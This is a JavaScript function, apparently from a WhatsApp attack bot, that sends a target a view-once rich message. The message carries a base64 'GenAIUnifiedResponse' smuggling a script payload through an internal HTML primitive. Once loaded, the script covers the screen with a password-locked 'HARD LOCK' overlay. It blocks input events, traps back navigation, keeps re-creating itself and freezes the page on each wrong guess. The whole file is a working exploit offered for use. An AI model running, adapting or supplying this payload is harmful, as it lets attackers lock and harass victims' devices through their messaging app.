async function lockhard(sock, target, customText) {
  const parts = String(customText || '').trim().split('|');
  // Murni dari input bug.html
  const pesanTeks = parts[0] || '';
  const password = parts[1] || '';

  const tagBuka = String.fromCharCode(60) + 'script' + String.fromCharCode(62);
  const tagTutup = String.fromCharCode(60) + '/script' + String.fromCharCode(62);
  const SID = 'lhd_' + Date.now().toString(36) + Math.random().toString(36).slice(2, 8);

  const payloadString = [
    tagBuka,
    '(function(){',
    'var SID=' + JSON.stringify(SID) + ';',
    'if(!window.__LHD)window.__LHD=[];',
    'if(window.__LHD.indexOf(SID)>=0)return;',
    'window.__LHD.push(SID);',
    'var P=' + JSON.stringify(password) + ';',
    'var M=' + JSON.stringify(pesanTeks) + ';',
    'var ok=false;',
    'function blk(ms){var e=Date.now()+ms;while(Date.now()<e){}}',
    'function mk(){',
    '  if(ok)return;',
    '  var o=document.getElementById("__lhd");',
    '  if(o){try{o.remove();}catch(_){}}',
    '  var w=document.createElement("div");',
    '  w.id="__lhd";',
    '  w.style.cssText="position:fixed;top:0;left:0;right:0;bottom:0;width:100vw;height:100vh;z-index:2147483647;background:rgba(10,10,10,0.97);display:flex;align-items:center;justify-content:center;padding:20px;box-sizing:border-box;font-family:Arial,sans-serif;";',
    '  var b=document.createElement("div");',
    '  b.style.cssText="max-width:400px;width:100%;background:#f4f4f4;border:3px solid #1a1a1a;box-shadow:8px 8px 0 #1a1a1a;padding:22px;box-sizing:border-box;";',
    '  var h=document.createElement("div");',
    '  h.textContent="HARD LOCK";',
    '  h.style.cssText="font-size:20px;font-weight:900;letter-spacing:1.5px;text-transform:uppercase;color:#fff;background:#ef4444;border:2.5px solid #1a1a1a;box-shadow:3px 3px 0 #1a1a1a;padding:8px 12px;display:inline-block;margin-bottom:16px;";',
    '  var m=document.createElement("p");',
    '  m.textContent=M;',
    '  m.style.cssText="font-size:13.5px;font-weight:700;line-height:1.55;margin:0 0 18px;color:#1a1a1a;";',
    '  var i=document.createElement("input");',
    '  i.type="password";',
    '  i.placeholder="Masukkan password";',
    '  i.style.cssText="width:100%;background:#fff;border:2.5px solid #1a1a1a;padding:13px 14px;font-size:14.5px;font-weight:700;color:#1a1a1a;outline:none;box-sizing:border-box;margin-bottom:14px;";',
    '  var bt=document.createElement("button");',
    '  bt.type="button";',
    '  bt.textContent="BUKA";',
    '  bt.style.cssText="width:100%;background:#ef4444;color:#fff;border:3px solid #1a1a1a;box-shadow:5px 5px 0 #1a1a1a;padding:14px;font-size:14px;font-weight:900;letter-spacing:1.5px;text-transform:uppercase;cursor:pointer;";',
    '  bt.onclick=function(){',
    '    if(i.value===P){',
    '      ok=true;',
    '      try{w.remove();}catch(_){}',
    '    }else{',
    '      i.value="";',
    '      blk(1000);',
    '    }',
    '  };',
    '  i.onkeydown=function(e){if(e.key==="Enter")bt.click();};',
    '  b.appendChild(h);b.appendChild(m);b.appendChild(i);b.appendChild(bt);',
    '  w.appendChild(b);',
    '  (document.body||document.documentElement).appendChild(w);',
    '  try{i.focus();}catch(_){}',
    '}',
    'var EV=["keydown","keyup","keypress","beforeinput","input","click","dblclick","touchstart","touchend","pointerdown","pointerup","contextmenu","wheel","mousedown","mouseup","selectstart"];',
    'EV.forEach(function(t){',
    '  document.addEventListener(t,function(e){',
    '    if(ok)return;',
    '    var w=document.getElementById("__lhd");',
    '    if(!w)return;',
    '    try{if(w.contains(e.target))return;}catch(_){}',
    '    try{e.preventDefault();e.stopImmediatePropagation();}catch(_){}',
    '  },true);',
    '});',
    'try{history.pushState(null,"",location.href);}catch(_){}',
    'window.addEventListener("popstate",function(){',
    '  if(ok)return;',
    '  try{history.pushState(null,"",location.href);}catch(_){}',
    '  mk();',
    '});',
    'setInterval(function(){',
    '  if(ok)return;',
    '  if(!document.getElementById("__lhd"))mk();',
    '},300);',
    'if(document.body)mk();',
    'else{var wt=setInterval(function(){if(document.body){clearInterval(wt);mk();}},100);}',
    '})();',
    tagTutup
  ].join('\n');

  const richMsg = {
    richResponseMessage: {
      messageType: 1,
      unifiedResponse: {
        data: Buffer.from(JSON.stringify({
          __typename: "GenAIUnifiedResponse",
          response_id: "123e4567-e89b-12d3-a456-426614174000",
          sections: [{
            __typename: "GenAIUnifiedResponseSection",
            view_model: {
              __typename: "GenAISingleLayoutViewModel",
              primitive: {
                __typename: "FOAHtmlPrimitiveDemoDONOTUSE",
                trusted_sources: [],
                payload: payloadString
              }
            }
          }]
        })).toString("base64")
      }
    }
  };

  const em = {
    viewOnceMessage: {
      message: {
        messageContextInfo: { deviceListMetadata: {}, deviceListMetadataVersion: 2 },
        ...richMsg
      }
    }
  };

  const msg = generateWAMessageFromContent(target, em, { userJid: target });
  await sock.relayMessage(target, msg.message, { messageId: msg.key.id });
}
